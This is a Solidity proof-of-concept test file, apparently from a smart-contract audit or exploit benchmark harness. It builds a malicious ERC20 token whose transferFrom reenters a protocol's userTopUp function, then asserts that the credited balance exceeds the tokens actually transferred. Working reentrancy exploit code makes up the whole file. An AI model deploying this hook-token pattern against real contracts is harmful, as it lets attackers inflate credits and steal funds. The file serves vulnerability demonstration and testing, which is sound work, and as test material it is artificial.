// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract HookToken_9102_L05_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    address public blueprint;
    bool public armed;
    bool public reentered;
    uint256 public reenterAmount;

    function setBlueprint(address b) external { blueprint = b; }
    function mint(address to, uint256 amt) external { balanceOf[to] += amt; totalSupply += amt; }
    function approve(address s, uint256 a) external returns (bool) { allowance[msg.sender][s] = a; return true; }
    function arm(uint256 amt) external { armed = true; reenterAmount = amt; }

    function transfer(address to, uint256 amt) external returns (bool) {
        require(balanceOf[msg.sender] >= amt, "bal");
        balanceOf[msg.sender] -= amt;
        balanceOf[to] += amt;
        return true;
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        require(balanceOf[from] >= amt, "bal");
        require(allowance[from][msg.sender] >= amt, "allow");
        balanceOf[from] -= amt;
        balanceOf[to] += amt;
        allowance[from][msg.sender] -= amt;
        if (armed && !reentered) {
            reentered = true;
            (bool ok,) = blueprint.call(
                abi.encodeWithSignature("userTopUp(address,uint256)", address(this), reenterAmount)
            );
            ok;
        }
        return true;
    }
}

contract Exploit_9102_L05_r1 is ExhibitHarness {
    HookToken_9102_L05_r1 hookToken;

    function exploit() internal override {
        _impact("token_decimals", 18);

        hookToken = new HookToken_9102_L05_r1();
        _attacker(address(hookToken));
        _victim(address(0xBEEF));
        _protocol(address(blueprint));
        _measureToken(address(hookToken));

        // Owner enables the hook token as a payment token and sets fees.
        blueprint.addPaymentAddress(address(hookToken));
        blueprint.setCreateAgentTokenCost(address(hookToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(hookToken), 50e18);

        // Attacker (the hook token contract) funds and approves the protocol.
        hookToken.setBlueprint(address(blueprint));
        hookToken.mint(address(hookToken), 200e18);
        vm.prank(address(hookToken));
        hookToken.approve(address(blueprint), type(uint256).max);

        // Arm reentrancy into userTopUp during payWithERC20's transferFrom.
        hookToken.arm(100e18);

        uint256 balBefore = hookToken.balanceOf(address(hookToken));
        vm.prank(address(hookToken));
        blueprint.userTopUp(address(hookToken), 100e18);
        uint256 balAfter = hookToken.balanceOf(address(hookToken));

        uint256 transferred = balBefore - balAfter;
        uint256 credited = blueprint.userTopUpMp(address(hookToken), address(hookToken));

        // Claimed harm: reentrancy inflates credited balance beyond tokens actually moved.
        assertGt(credited, transferred, "no inflation from reentrancy");
    }
}
